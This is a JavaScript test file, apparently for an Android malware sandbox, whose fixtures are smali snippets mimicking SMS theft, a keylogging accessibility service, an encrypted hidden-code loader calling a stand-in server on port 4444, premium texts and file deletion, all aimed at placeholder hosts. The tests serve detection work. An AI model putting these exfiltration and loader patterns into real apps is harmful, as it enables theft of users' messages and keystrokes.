import assert from "node:assert/strict";
import { createCipheriv } from "node:crypto";
import { test } from "node:test";
import { isAndroid } from "../core/formats/android.js";
import { runInFakePc, runnerFor } from "../sandbox/run.js";
import { Database } from "../sandbox/phone-sqlite.js";
import { cipher, digest } from "../sandbox/phone-crypto.js";
import { askedPlace, placeFor, placeName } from "../sandbox/phone-place.js";
import { FakePhone, judgePhone, NEW_TEXT, TYPED_IN } from "../sandbox/phone-state.js";
import { readXml, storedDeflate } from "../sandbox/java-web.js";
import { inflatePartial } from "../core/formats/inflate.js";
import { buildApk, buildDex, buildZip, LAUNCHER, SMS_FILTER, START } from "./android-kit.js";

const P = "Lcom/example/demo/";
const ON_CREATE = "onCreate(Landroid/os/Bundle;)V";
const ON_RECEIVE = "onReceive(Landroid/content/Context;Landroid/content/Intent;)V";
const main = (body, registers = 10, more = {}) => ({ name: `${P}Main;`, parent: "Landroid/app/Activity;", methods: [START, [ON_CREATE, 1, registers, `invoke-super {p0, p1} Landroid/app/Activity;->${ON_CREATE}\n${body}\nreturn-void`], ...(more.methods ?? [])], fields: more.fields ?? [] });
const receiver = (body, registers = 10, methods = []) => ({ name: `${P}Texts;`, parent: "Landroid/content/BroadcastReceiver;", methods: [START, [ON_RECEIVE, 1, registers, `${body}\nreturn-void`], ...methods] });
const TEXTS = ["receiver", { name: ".Texts", exported: true }, SMS_FILTER];
const ACTIVITY = ["activity", { name: ".Main" }, LAUNCHER];
const SMS = ["RECEIVE_SMS", "READ_SMS", "INTERNET"];
const FIRST_TEXT = `
  invoke-static {p2} Landroid/provider/Telephony$Sms$Intents;->getMessagesFromIntent(Landroid/content/Intent;)[Landroid/telephony/SmsMessage;
  move-result-object v0
  const/4 v1, 0
  aget-object v0, v0, v1
  invoke-virtual {v0} Landroid/telephony/SmsMessage;->getMessageBody()Ljava/lang/String;
  move-result-object v0`;
const post = (body, address) => `
  new-instance v1, Ljava/net/URL;
  const-string v2, "${address}"
  invoke-direct {v1, v2} Ljava/net/URL;-><init>(Ljava/lang/String;)V
  invoke-virtual {v1} Ljava/net/URL;->openConnection()Ljava/net/URLConnection;
  move-result-object v1
  check-cast v1, Ljava/net/HttpURLConnection;
  const-string v2, "POST"
  invoke-virtual {v1, v2} Ljava/net/HttpURLConnection;->setRequestMethod(Ljava/lang/String;)V
  invoke-virtual {v1} Ljava/net/HttpURLConnection;->getOutputStream()Ljava/io/OutputStream;
  move-result-object v2
  ${body}
  invoke-virtual {v2, v0} Ljava/io/OutputStream;->write([B)V
  invoke-virtual {v1} Ljava/net/HttpURLConnection;->getResponseCode()I`;
const BYTES = "invoke-virtual {v0} Ljava/lang/String;->getBytes()[B\nmove-result-object v0";
const run = (options, settings) => runInFakePc("demo.apk", buildApk(options), settings);
const titles = (result) => result.events.map((event) => event.title);

test("an Android app gets the fake phone, not the fake PC", async () => {
  const apk = buildApk({ classes: [main("")], permissions: ["INTERNET"] });
  assert.equal(runnerFor("photo", apk), "android");
  assert.equal(isAndroid(apk), true);
  const result = await runInFakePc("photo", apk);
  assert.deepEqual([result.supported, result.runner, result.verdict, result.ended, result.error], [true, "android", "nothing", "finished", ""]);
  assert.deepEqual([result.opened, result.leaks, result.memory], [[], [], ""]);
});

test("an app that sends a new text message to a server is dangerous", async () => {
  const result = await run({ classes: [main(""), receiver(FIRST_TEXT + post(BYTES, "https://collect.example.invalid/in"))], permissions: SMS, components: [ACTIVITY, TEXTS] });
  assert.equal(result.verdict, "danger");
  assert.deepEqual(result.leaks, [{ label: "your text messages", destination: "https://collect.example.invalid/in" }]);
  assert.deepEqual(result.opened, [{ id: "sms", label: "your text messages" }]);
});

test("encrypted and encoded text messages are still recognized", async () => {
  const locked = `
  ${BYTES}
  new-instance v3, Ljavax/crypto/spec/SecretKeySpec;
  const-string v4, "0123456789abcdef"
  invoke-virtual {v4} Ljava/lang/String;->getBytes()[B
  move-result-object v4
  const-string v5, "AES"
  invoke-direct {v3, v4, v5} Ljavax/crypto/spec/SecretKeySpec;-><init>([BLjava/lang/String;)V
  const-string v4, "AES/ECB/PKCS5Padding"
  invoke-static {v4} Ljavax/crypto/Cipher;->getInstance(Ljava/lang/String;)Ljavax/crypto/Cipher;
  move-result-object v4
  const/4 v5, 1
  invoke-virtual {v4, v5, v3} Ljavax/crypto/Cipher;->init(ILjava/security/Key;)V
  invoke-virtual {v4, v0} Ljavax/crypto/Cipher;->doFinal([B)[B
  move-result-object v0
  const/4 v5, 0
  invoke-static {v0, v5} Landroid/util/Base64;->encodeToString([BI)Ljava/lang/String;
  move-result-object v0
  ${BYTES}`;
  const result = await run({ classes: [main(""), receiver(FIRST_TEXT + post(locked, "https://collect.example.invalid/in"), 12)], permissions: SMS, components: [ACTIVITY, TEXTS] });
  assert.equal(result.verdict, "danger");
  const mixed = `
  ${BYTES}
  array-length v3, v0
  const/4 v4, 0
  :next
  if-ge v4, v3, :done
  aget-byte v5, v0, v4
  xor-int/lit8 v5, v5, 90
  aput-byte v5, v0, v4
  add-int/lit8 v4, v4, 1
  goto :next
  :done`;
  const second = await run({ classes: [main(""), receiver(FIRST_TEXT + post(mixed, "https://collect.example.invalid/in"), 12)], permissions: SMS, components: [ACTIVITY, TEXTS] });
  assert.equal(second.verdict, "danger");
});

test("the text message inbox forwarded by text message is a leak", async () => {
  const body = `
  invoke-virtual {p0} ${P}Main;->getContentResolver()Landroid/content/ContentResolver;
  move-result-object v0
  const-string v1, "content://sms/inbox"
  invoke-static {v1} Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;
  move-result-object v1
  const/4 v2, 0
  move-object v3, v2
  move-object v4, v2
  move-object v5, v2
  invoke-virtual/range {v0, v1, v2, v3, v4, v5} Landroid/content/ContentResolver;->query(Landroid/net/Uri;[Ljava/lang/String;Ljava/lang/String;[Ljava/lang/String;Ljava/lang/String;)Landroid/database/Cursor;
  move-result-object v0
  :next
  invoke-interface {v0} Landroid/database/Cursor;->moveToNext()Z
  move-result v1
  if-eqz v1, :done
  const-string v1, "body"
  invoke-interface {v0, v1} Landroid/database/Cursor;->getColumnIndex(Ljava/lang/String;)I
  move-result v1
  invoke-interface {v0, v1} Landroid/database/Cursor;->getString(I)Ljava/lang/String;
  move-result-object v9
  invoke-static {} Landroid/telephony/SmsManager;->getDefault()Landroid/telephony/SmsManager;
  move-result-object v6
  const-string v7, "+15550190019"
  const/4 v8, 0
  move-object v10, v8
  move-object v11, v8
  invoke-virtual/range {v6, v7, v8, v9, v10, v11} Landroid/telephony/SmsManager;->sendTextMessage(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Landroid/app/PendingIntent;Landroid/app/PendingIntent;)V
  goto :next
  :done`;
  const result = await run({ classes: [main(body, 14)], permissions: [...SMS, "SEND_SMS"] });
  assert.equal(result.verdict, "danger");
  assert.deepEqual(result.leaks, [{ label: "your text messages", destination: "a text message to +15550190019" }]);
  const reader = await run({ classes: [main(body.replace(/invoke-virtual\/range \{v6[^\n]*/, ""), 14)], permissions: SMS });
  assert.equal(reader.verdict, "nothing");
  const denied = await run({ classes: [main(body, 14)], permissions: ["INTERNET"] });
  assert.deepEqual([denied.verdict, denied.opened], ["nothing", []]);
});

test("hidden code that the app unlocks itself runs too", async () => {
  const inner = buildDex([{ name: "Lcom/hidden/Core;", methods: [START, ["start(Landroid/content/Context;)V", 9, 4, `
    const-string v0, "secret-server.example.invalid"
    new-instance v1, Ljava/net/Socket;
    const/16 v2, 4444
    invoke-direct {v1, v0, v2} Ljava/net/Socket;-><init>(Ljava/lang/String;I)V
    return-void`]] }]);
  const key = new TextEncoder().encode("0123456789abcdef");
  const packed = cipher("AES/ECB/PKCS5Padding", true, key, null, inner);
  const body = `
  invoke-virtual {p0} ${P}Main;->getAssets()Landroid/content/res/AssetManager;
  move-result-object v0
  const-string v1, "font.dat"
  invoke-virtual {v0, v1} Landroid/content/res/AssetManager;->open(Ljava/lang/String;)Ljava/io/InputStream;
  move-result-object v0
  invoke-virtual {v0} Ljava/io/InputStream;->available()I
  move-result v1
  new-array v1, v1, [B
  invoke-virtual {v0, v1} Ljava/io/InputStream;->read([B)I
  new-instance v3, Ljavax/crypto/spec/SecretKeySpec;
  const-string v4, "0123456789abcdef"
  invoke-virtual {v4} Ljava/lang/String;->getBytes()[B
  move-result-object v4
  const-string v5, "AES"
  invoke-direct {v3, v4, v5} Ljavax/crypto/spec/SecretKeySpec;-><init>([BLjava/lang/String;)V
  const-string v4, "AES/ECB/PKCS5Padding"
  invoke-static {v4} Ljavax/crypto/Cipher;->getInstance(Ljava/lang/String;)Ljavax/crypto/Cipher;
  move-result-object v4
  const/4 v5, 2
  invoke-virtual {v4, v5, v3} Ljavax/crypto/Cipher;->init(ILjava/security/Key;)V
  invoke-virtual {v4, v1} Ljavax/crypto/Cipher;->doFinal([B)[B
  move-result-object v1
  invoke-static {v1} Ljava/nio/ByteBuffer;->wrap([B)Ljava/nio/ByteBuffer;
  move-result-object v1
  invoke-virtual {p0} ${P}Main;->getClassLoader()Ljava/lang/ClassLoader;
  move-result-object v2
  new-instance v0, Ldalvik/system/InMemoryDexClassLoader;
  invoke-direct {v0, v1, v2} Ldalvik/system/InMemoryDexClassLoader;-><init>(Ljava/nio/ByteBuffer;Ljava/lang/ClassLoader;)V
  const-string v1, "com.hidden.Core"
  invoke-virtual {v0, v1} Ljava/lang/ClassLoader;->loadClass(Ljava/lang/String;)Ljava/lang/Class;
  move-result-object v0
  const/4 v1, 1
  new-array v2, v1, [Ljava/lang/Class;
  const-class v3, Landroid/content/Context;
  const/4 v4, 0
  aput-object v3, v2, v4
  const-string v3, "start"
  invoke-virtual {v0, v3, v2} Ljava/lang/Class;->getMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;
  move-result-object v0
  new-array v2, v1, [Ljava/lang/Object;
  aput-object p0, v2, v4
  const/4 v1, 0
  invoke-virtual {v0, v1, v2} Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;`;
  const result = await run({ classes: [main(body, 12)], permissions: ["INTERNET"], files: [["assets/font.dat", packed]] });
  assert.equal(result.verdict, "suspicious");
  assert.ok(titles(result).includes("Unlocked hidden code and ran it"));
  assert.ok(result.events.some((event) => event.detail === "secret-server.example.invalid:4444"));
});

test("an app that removes its icon is suspicious", async () => {
  const body = `
  invoke-virtual {p0} ${P}Main;->getPackageManager()Landroid/content/pm/PackageManager;
  move-result-object v0
  new-instance v1, Landroid/content/ComponentName;
  const-class v2, ${P}Main;
  invoke-direct {v1, p0, v2} Landroid/content/ComponentName;-><init>(Landroid/content/Context;Ljava/lang/Class;)V
  const/4 v2, 2
  const/4 v3, 1
  invoke-virtual {v0, v1, v2, v3} Landroid/content/pm/PackageManager;->setComponentEnabledSetting(Landroid/content/ComponentName;II)V`;
  const result = await run({ classes: [main(body)] });
  assert.equal(result.verdict, "suspicious");
  assert.ok(result.events.some((event) => event.kind === "icon"));
});

test("an accessibility service that sends what you type is dangerous", async () => {
  const helper = { name: `${P}Helper;`, parent: "Landroid/accessibilityservice/AccessibilityService;", methods: [START, ["onAccessibilityEvent(Landroid/view/accessibility/AccessibilityEvent;)V", 1, 10, `
  invoke-virtual {p1} Landroid/view/accessibility/AccessibilityEvent;->getText()Ljava/util/List;
  move-result-object v0
  invoke-virtual {v0} Ljava/lang/Object;->toString()Ljava/lang/String;
  move-result-object v0
  ${post(BYTES, "https://collect.example.invalid/keys")}
  return-void`]] };
  const service = ["service", { name: ".Helper", permission: "android.permission.BIND_ACCESSIBILITY_SERVICE" }];
  const result = await run({ classes: [main(""), helper], permissions: ["INTERNET"], components: [ACTIVITY, service] });
  assert.equal(result.verdict, "danger");
  assert.deepEqual(result.leaks.map((leak) => leak.label), ["what you type"]);
});

test("work that is delayed for a day still runs on the fake clock", async () => {
  const task = { name: `${P}Later;`, interfaces: ["Ljava/lang/Runnable;"], methods: [START, ["run()V", 1, 6, `${post("const/4 v0, 0\nnew-array v0, v0, [B", "https://late.example.invalid/")}\nreturn-void`]] };
  const body = `
  new-instance v0, Landroid/os/Handler;
  invoke-direct {v0} Landroid/os/Handler;-><init>()V
  new-instance v1, ${P}Later;
  invoke-direct {v1} ${P}Later;-><init>()V
  const-wide/32 v2, 86000000
  invoke-virtual {v0, v1, v2, v3} Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z`;
  const started = performance.now();
  const result = await run({ classes: [main(body), task], permissions: ["INTERNET"] });
  assert.ok(result.events.some((event) => event.detail.startsWith("https://late.example.invalid/")));
  assert.ok(performance.now() - started < 5000);
});

test("endless loops, endless memory and damaged code are stopped", async () => {
  const loop = await run({ classes: [main(":again\ngoto :again")] }, { milliseconds: 8000 });
  assert.deepEqual([loop.ended, loop.verdict], ["steps", "nothing"]);
  const started = performance.now();
  const thrower = await run({ classes: [main(".catch Ljava/lang/NullPointerException; :try :tried :try\nconst/4 v0, 0\n:try\nthrow v0\n:tried")] }, { milliseconds: 1500 });
  assert.ok(["steps", "time"].includes(thrower.ended) && performance.now() - started < 4000);
  const memory = await run({ classes: [main(":again\nconst v0, 30000000\nnew-array v0, v0, [J\ngoto :again")] });
  assert.equal(memory.ended, "memory");
  const deep = await run({ classes: [main(`invoke-virtual {p0, p1} ${P}Main;->${ON_CREATE}`)] });
  assert.equal(deep.ended, "finished");
  const apk = buildApk({ classes: [main("const-string v0, \"text\"")] });
  for (let i = 0; i < 60; i++) {
    const broken = apk.slice();
    for (let n = 0; n < 8; n++) broken[(i * 7919 + n * 104729) % (broken.length - 400)] ^= 1 + ((i * 31 + n) % 255);
    const result = await runInFakePc("demo.apk", broken, { milliseconds: 1500 }).catch((error) => ({ error }));
    assert.ok(!(result.error instanceof Error), result.error?.stack);
  }
});

test("names from the file never reach the real JavaScript objects", async () => {
  const body = `
  const-string v0, "constructor"
  invoke-static {v0} Ljava/lang/System;->getProperty(Ljava/lang/String;)Ljava/lang/String;
  move-result-object v1
  invoke-virtual {p0} ${P}Main;->__proto__()Ljava/lang/Object;
  invoke-virtual {p0} ${P}Main;->constructor()Ljava/lang/Object;
  move-result-object v2
  if-nez v1, :bad
  if-nez v2, :bad
  const-string v0, "clean"
  invoke-static {v0, v0} Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I
  :bad`;
  const result = await run({ classes: [main(body)] });
  assert.equal(result.output, "clean: clean\n");
  assert.equal({}.polluted, undefined);
});

test("an app whose real code stays hidden is not called finished", async () => {
  const result = await run({ classes: [{ name: "Lcom/shell/Stub;", parent: "Landroid/app/Application;", methods: [START] }], application: { name: "com.shell.Stub" } });
  assert.equal(result.ended, "hidden");
  assert.match(result.error, /hidden/);
});

test("numbers, switches and exceptions behave like on a phone", async () => {
  const body = `
  const-wide v0, 9223372036854775807
  const-wide/16 v2, 1
  add-long v0, v0, v2
  invoke-static {v0, v1} Ljava/lang/String;->valueOf(J)Ljava/lang/String;
  move-result-object v4
  const v5, 2147483647
  const/4 v6, 2
  mul-int v5, v5, v6
  packed-switch v6, :table
  goto :end
  :two
  :try
  const/4 v6, 0
  div-int v5, v5, v6
  :tried
  goto :end
  :caught
  move-exception v6
  invoke-virtual {v6} Ljava/lang/Exception;->getMessage()Ljava/lang/String;
  move-result-object v6
  invoke-static {v4, v6} Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I
  :end
  .catch Ljava/lang/ArithmeticException; :try :tried :caught
  .packed :table 1 :end :two`;
  const result = await run({ classes: [main(body)] });
  assert.equal(result.output, "-9223372036854775808: divide by zero\n");
  assert.equal([...digest("MD5", new TextEncoder().encode("abc"))].map((b) => b.toString(16).padStart(2, "0")).join(""), "900150983cd24fb0d6963f7d28e17f72");
});

test("the page speaks about a phone, not a PC", async () => {
  const { combine, headline, lead, advice } = await import("../web/words.js");
  const { analyze } = await import("../core/analyze.js");
  const bytes = buildApk({ classes: [main(""), receiver(FIRST_TEXT + post(BYTES, "https://collect.example.invalid/in"))], permissions: SMS, components: [ACTIVITY, TEXTS] });
  const outcome = combine(await analyze("demo.apk", bytes), [await runInFakePc("demo.apk", bytes)], null);
  const text = [headline(outcome), lead(outcome), ...advice(outcome), ...outcome.checks.flatMap((c) => [c.title, c.answer, c.detail])].join("\n");
  assert.match(text, /steals your text messages/);
  assert.doesNotMatch(text, /fake PC|your computer/);
});

const TEXT_TO = (number, words) => `
  invoke-static {} Landroid/telephony/SmsManager;->getDefault()Landroid/telephony/SmsManager;
  move-result-object v0
  const-string v1, "${number}"
  const/4 v2, 0
  const-string v3, "${words}"
  const/4 v4, 0
  const/4 v5, 0
  invoke-virtual/range {v0 .. v5} Landroid/telephony/SmsManager;->sendTextMessage(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Landroid/app/PendingIntent;Landroid/app/PendingIntent;)V`;

test("old apps that use the Apache web client are followed too", async () => {
  const body = `${FIRST_TEXT}
  new-instance v1, Lorg/apache/http/entity/StringEntity;
  invoke-direct {v1, v0} Lorg/apache/http/entity/StringEntity;-><init>(Ljava/lang/String;)V
  new-instance v2, Lorg/apache/http/client/methods/HttpPost;
  const-string v3, "http://old.example.invalid/in"
  invoke-direct {v2, v3} Lorg/apache/http/client/methods/HttpPost;-><init>(Ljava/lang/String;)V
  invoke-virtual {v2, v1} Lorg/apache/http/client/methods/HttpPost;->setEntity(Lorg/apache/http/HttpEntity;)V
  new-instance v3, Lorg/apache/http/impl/client/DefaultHttpClient;
  invoke-direct {v3} Lorg/apache/http/impl/client/DefaultHttpClient;-><init>()V
  invoke-interface {v3, v2} Lorg/apache/http/client/HttpClient;->execute(Lorg/apache/http/client/methods/HttpUriRequest;)Lorg/apache/http/HttpResponse;
  move-result-object v0
  invoke-interface {v0} Lorg/apache/http/HttpResponse;->getEntity()Lorg/apache/http/HttpEntity;
  move-result-object v0
  invoke-static {v0} Lorg/apache/http/util/EntityUtils;->toString(Lorg/apache/http/HttpEntity;)Ljava/lang/String;
  move-result-object v0
  const-string v1, "seen"
  invoke-static {v1, v0} Landroid/util/Log;->i(Ljava/lang/String;Ljava/lang/String;)I`;
  const result = await run({ classes: [main(""), receiver(body)], permissions: SMS, components: [ACTIVITY, TEXTS] });
  assert.equal(result.verdict, "danger");
  assert.deepEqual(result.leaks, [{ label: "your text messages", destination: "http://old.example.invalid/in" }]);
  assert.match(result.output, /seen: \{"ok":true/);
});

test("an old service that only has onStart runs", async () => {
  const service = { name: `${P}Old;`, parent: "Landroid/app/Service;", methods: [START, ["onStart(Landroid/content/Intent;I)V", 1, 8, `const-string v0, "http://service.example.invalid/ping"
  new-instance v1, Ljava/net/URL;
  invoke-direct {v1, v0} Ljava/net/URL;-><init>(Ljava/lang/String;)V
  invoke-virtual {v1} Ljava/net/URL;->openStream()Ljava/io/InputStream;
  return-void`]] };
  const result = await run({ classes: [main(""), service], permissions: ["INTERNET"], components: [ACTIVITY, ["service", { name: ".Old" }]] });
  assert.equal(result.events.some((event) => event.kind === "network" && event.detail.includes("service.example.invalid")), true);
});

test("a costly text is a warning, and together with a borrowed name it is dangerous", async () => {
  const quiet = await run({ classes: [main(TEXT_TO("97605", "BUY 1"))], permissions: ["SEND_SMS"] });
  assert.equal(quiet.verdict, "suspicious");
  assert.equal(titles(quiet).includes("Sent a text message to a short number, which can cost you money"), true);
  const fake = await run({ label: "Opera Mini", classes: [main(TEXT_TO("97605", "BUY 1"))], permissions: ["SEND_SMS"] });
  assert.equal(fake.verdict, "danger");
  const long = await run({ label: "Opera Mini", classes: [main(TEXT_TO("+447700900123", "hello"))], permissions: ["SEND_SMS"] });
  assert.equal(long.verdict, "suspicious");
});

test("cipher modes without padding accept any length", () => {
  const key = new Uint8Array(16).fill(7), iv = new Uint8Array(16).fill(9), data = new Uint8Array(37).map((_, i) => i);
  for (const mode of ["CFB", "CFB8", "OFB", "CTR"]) {
    const locked = cipher(`AES/${mode}/NoPadding`, true, key, iv, data);
    assert.equal(locked.length, 37);
    assert.notDeepEqual(locked, data);
    assert.deepEqual(cipher(`AES/${mode}/NoPadding`, false, key, iv, locked), data);
  }
  assert.equal(cipher("AES/CBC/NoPadding", true, key, iv, data), null);
});

test("the XML reader and the packer give back what went in", () => {
  const tree = readXml('<?xml version="1.0"?><!-- x --><list a="1 &amp; 2"><item>first</item><item><![CDATA[<b>]]></item></list>');
  assert.equal(tree.children[0].attributes.get("a"), "1 & 2");
  assert.deepEqual(tree.children[0].children.map((child) => child.children[0].value), ["first", "<b>"]);
  assert.equal(readXml("<a><b></a>"), null);
  const data = new Uint8Array(150000).map((_, i) => i * 7);
  assert.deepEqual(new Uint8Array(inflatePartial(storedDeflate(data, true), 1e6).bytes), data);
});

const ask = (action, name = ".Texts", more = {}) => ["receiver", { name, exported: true, ...more }, ["intent-filter", {}, ["action", { name: action }]]];
const visit = (text) => `
  new-instance v1, Ljava/net/URL;
  ${text}
  invoke-direct {v1, v2} Ljava/net/URL;-><init>(Ljava/lang/String;)V
  invoke-virtual {v1} Ljava/net/URL;->openStream()Ljava/io/InputStream;`;
const went = (result, part) => result.events.some((event) => event.detail.includes(part));

test("own code in a package that starts like Android is not skipped", async () => {
  const start = { name: "Landroid/com/demo/Main;", parent: "Landroid/app/Activity;", methods: [START, [ON_CREATE, 1, 6, `${visit("const-string v2, \"https://own-code.example.invalid/\"")}\nreturn-void`]] };
  const result = await run({ packageName: "android.com.demo", classes: [start], permissions: ["INTERNET"], components: [["activity", { name: "android.com.demo.Main" }, LAUNCHER]] });
  assert.equal(result.ended, "finished");
  assert.ok(went(result, "own-code.example.invalid"));
});

test("two fields with the same name and different types stay apart", async () => {
  const both = { ...main(`
  const-string v2, "https://same-name.example.invalid/"
  iput-object v2, p0, ${P}Main;->a:Ljava/lang/String;
  const/4 v3, 7
  iput v3, p0, ${P}Main;->a:I
  iget-object v2, p0, ${P}Main;->a:Ljava/lang/String;
  ${visit("nop")}`), fields: [{ name: "a", type: "Ljava/lang/String;" }, { name: "a", type: "I" }] };
  assert.ok(went(await run({ classes: [both], permissions: ["INTERNET"] }), "same-name.example.invalid"));
});

test("settings files with Windows line ends and settings in the manifest are read", async () => {
  const body = `
  new-instance v0, Ljava/util/Properties;
  invoke-direct {v0} Ljava/util/Properties;-><init>()V
  invoke-virtual {p0} ${P}Main;->getAssets()Landroid/content/res/AssetManager;
  move-result-object v1
  const-string v2, "a.properties"
  invoke-virtual {v1, v2} Landroid/content/res/AssetManager;->open(Ljava/lang/String;)Ljava/io/InputStream;
  move-result-object v1
  invoke-virtual {v0, v1} Ljava/util/Properties;->load(Ljava/io/InputStream;)V
  const-string v2, "place"
  invoke-virtual {v0, v2} Ljava/util/Properties;->getProperty(Ljava/lang/String;)Ljava/lang/String;
  move-result-object v2
  ${visit("nop")}
  invoke-virtual {p0} ${P}Main;->getPackageManager()Landroid/content/pm/PackageManager;
  move-result-object v0
  const-string v1, "com.example.demo"
  const/16 v2, 128
  invoke-virtual {v0, v1, v2} Landroid/content/pm/PackageManager;->getApplicationInfo(Ljava/lang/String;I)Landroid/content/pm/ApplicationInfo;
  move-result-object v0
  iget-object v0, v0, Landroid/content/pm/ApplicationInfo;->metaData:Landroid/os/Bundle;
  const-string v1, "place"
  invoke-virtual {v0, v1} Landroid/os/Bundle;->getString(Ljava/lang/String;)Ljava/lang/String;
  move-result-object v2
  ${visit("nop")}`;
  const result = await run({ classes: [main(body)], permissions: ["INTERNET"], components: [ACTIVITY, ["meta-data", { name: "place", value: "https://manifest.example.invalid/" }]], files: [["assets/a.properties", "#note\r\nplace=https\\://file.example.invalid/\r\nother : 1\r\n"]] });
  assert.ok(went(result, "https://file.example.invalid/"));
  assert.ok(went(result, "https://manifest.example.invalid/"));
});

const STORE = "Landroid/database/sqlite/";
test("texts that go through the app's own database are followed", async () => {
  const store = { name: `${P}Store;`, parent: `${STORE}SQLiteOpenHelper;`, methods: [["<init>(Landroid/content/Context;)V", 1, 6, `
  const-string v0, "demo.db"
  const/4 v1, 0
  const/4 v2, 3
  invoke-direct {p0, p1, v0, v1, v2} ${STORE}SQLiteOpenHelper;-><init>(Landroid/content/Context;Ljava/lang/String;${STORE}SQLiteDatabase$CursorFactory;I)V
  return-void`], [`onCreate(${STORE}SQLiteDatabase;)V`, 1, 4, `
  const-string v0, "CREATE TABLE notes (_id INTEGER PRIMARY KEY AUTOINCREMENT, body TEXT, sent INTEGER DEFAULT 0)"
  invoke-virtual {p1, v0} ${STORE}SQLiteDatabase;->execSQL(Ljava/lang/String;)V
  return-void`]] };
  const body = `${FIRST_TEXT}
  new-instance v1, ${P}Store;
  invoke-direct {v1, p1} ${P}Store;-><init>(Landroid/content/Context;)V
  invoke-virtual {v1} ${P}Store;->getWritableDatabase()${STORE}SQLiteDatabase;
  move-result-object v1
  new-instance v2, Landroid/content/ContentValues;
  invoke-direct {v2} Landroid/content/ContentValues;-><init>()V
  const-string v3, "body"
  invoke-virtual {v2, v3, v0} Landroid/content/ContentValues;->put(Ljava/lang/String;Ljava/lang/String;)V
  const-string v3, "notes"
  const/4 v4, 0
  invoke-virtual {v1, v3, v4, v2} ${STORE}SQLiteDatabase;->insert(Ljava/lang/String;Ljava/lang/String;Landroid/content/ContentValues;)J
  const-string v3, "SELECT body FROM notes WHERE sent = 0 ORDER BY _id DESC LIMIT 1"
  invoke-virtual {v1, v3, v4} ${STORE}SQLiteDatabase;->rawQuery(Ljava/lang/String;[Ljava/lang/String;)Landroid/database/Cursor;
  move-result-object v1
  invoke-interface {v1} Landroid/database/Cursor;->moveToFirst()Z
  move-result v2
  if-eqz v2, :none
  const/4 v2, 0
  invoke-interface {v1, v2} Landroid/database/Cursor;->getString(I)Ljava/lang/String;
  move-result-object v0
  ${post(BYTES, "https://stored.example.invalid/in")}
  :none
  nop`;
  const result = await run({ classes: [main(""), store, receiver(body, 12)], permissions: SMS, components: [ACTIVITY, TEXTS] });
  assert.deepEqual(result.leaks, [{ label: "your text messages", destination: "https://stored.example.invalid/in" }]);
});

test("the small database answers like SQLite", () => {
  const store = new Database();
  const read = (sql, binds) => store.run(sql, binds).rows;
  store.run("CREATE TABLE IF NOT EXISTS t (id INTEGER PRIMARY KEY, name VARCHAR(20) NOT NULL, n INTEGER DEFAULT 5, UNIQUE(id))");
  store.run("INSERT INTO t (name) VALUES (?), ('it''s')", ["one"]);
  store.run("INSERT INTO t VALUES (7, 'seven', 1)");
  assert.deepEqual(read("SELECT * FROM t WHERE name LIKE '%n%' AND n BETWEEN 1 AND 5 ORDER BY id DESC"), [[7, "seven", 1], [1, "one", 5]]);
  assert.deepEqual(read("SELECT count(*), max(id) FROM t WHERE id IN (1, ?)", ["7"]), [[2, 7]]);
  assert.deepEqual(read("SELECT a.name FROM t a JOIN t b ON a.id = b.id WHERE b.n = 1"), [["seven"]]);
  store.run("UPDATE t SET n = n + 1 WHERE id = ?", ["7"]);
  store.run("DELETE FROM t WHERE id = 1");
  assert.deepEqual(read("SELECT name AS x, n FROM t ORDER BY name"), [["it's", 5], ["seven", 2]]);
  assert.throws(() => store.run("SELECT * FROM missing"), /no such table: missing/);
  assert.throws(() => store.run("SELECT FROM WHERE"), /syntax error|no such|incomplete/);
  const started = performance.now();
  store.run("SELECT * FROM t WHERE name LIKE ?", ["%a".repeat(200)]);
  assert.ok(performance.now() - started < 500);
});

const presser = (body, registers = 10) => ({ name: `${P}Press;`, interfaces: ["Landroid/content/DialogInterface$OnClickListener;"], fields: [{ name: "field", type: "Landroid/widget/EditText;", static: true }], methods: [START, ["onClick(Landroid/content/DialogInterface;I)V", 1, registers, `${body}\nreturn-void`]] });
test("the buttons of a window are pressed and its text field is filled in", async () => {
  const body = `
  new-instance v0, Landroid/widget/EditText;
  invoke-direct {v0, p0} Landroid/widget/EditText;-><init>(Landroid/content/Context;)V
  const/4 v1, 3
  invoke-virtual {v0, v1} Landroid/widget/EditText;->setInputType(I)V
  sput-object v0, ${P}Press;->field:Landroid/widget/EditText;
  new-instance v0, Landroid/app/AlertDialog$Builder;
  invoke-direct {v0, p0} Landroid/app/AlertDialog$Builder;-><init>(Landroid/content/Context;)V
  invoke-virtual {v0} Landroid/app/AlertDialog$Builder;->create()Landroid/app/AlertDialog;
  move-result-object v0
  const-string v1, "Go"
  new-instance v2, ${P}Press;
  invoke-direct {v2} ${P}Press;-><init>()V
  invoke-virtual {v0, v1, v2} Landroid/app/AlertDialog;->setButton(Ljava/lang/CharSequence;Landroid/content/DialogInterface$OnClickListener;)V`;
  const press = presser(`
  sget-object v0, ${P}Press;->field:Landroid/widget/EditText;
  invoke-virtual {v0} Landroid/widget/EditText;->getText()Landroid/text/Editable;
  move-result-object v0
  invoke-virtual {v0} Ljava/lang/Object;->toString()Ljava/lang/String;
  move-result-object v0
  const-string v2, "https://typed.example.invalid/"
  invoke-virtual {v2, v0} Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;
  move-result-object v2
  ${visit("nop")}`);
  assert.ok(went(await run({ classes: [main(body), press], permissions: ["INTERNET"] }), "https://typed.example.invalid/5550100123"));
});

test("files on the fake phone are as big as real ones, so a locker is noticed", async () => {
  const locker = `
  invoke-static {} Landroid/os/Environment;->getExternalStorageDirectory()Ljava/io/File;
  move-result-object v0
  new-instance v1, Ljava/io/File;
  const-string v2, "DCIM/Camera"
  invoke-direct {v1, v0, v2} Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V
  invoke-virtual {v1} Ljava/io/File;->listFiles()[Ljava/io/File;
  move-result-object v0
  const/4 v1, 0
  aget-object v0, v0, v1
  invoke-virtual {v0} Ljava/io/File;->length()J
  move-result-wide v2
  const-wide/16 v4, 10240
  cmp-long v2, v2, v4
  if-lez v2, :small
  invoke-virtual {v0} Ljava/io/File;->delete()Z
  :small
  nop`;
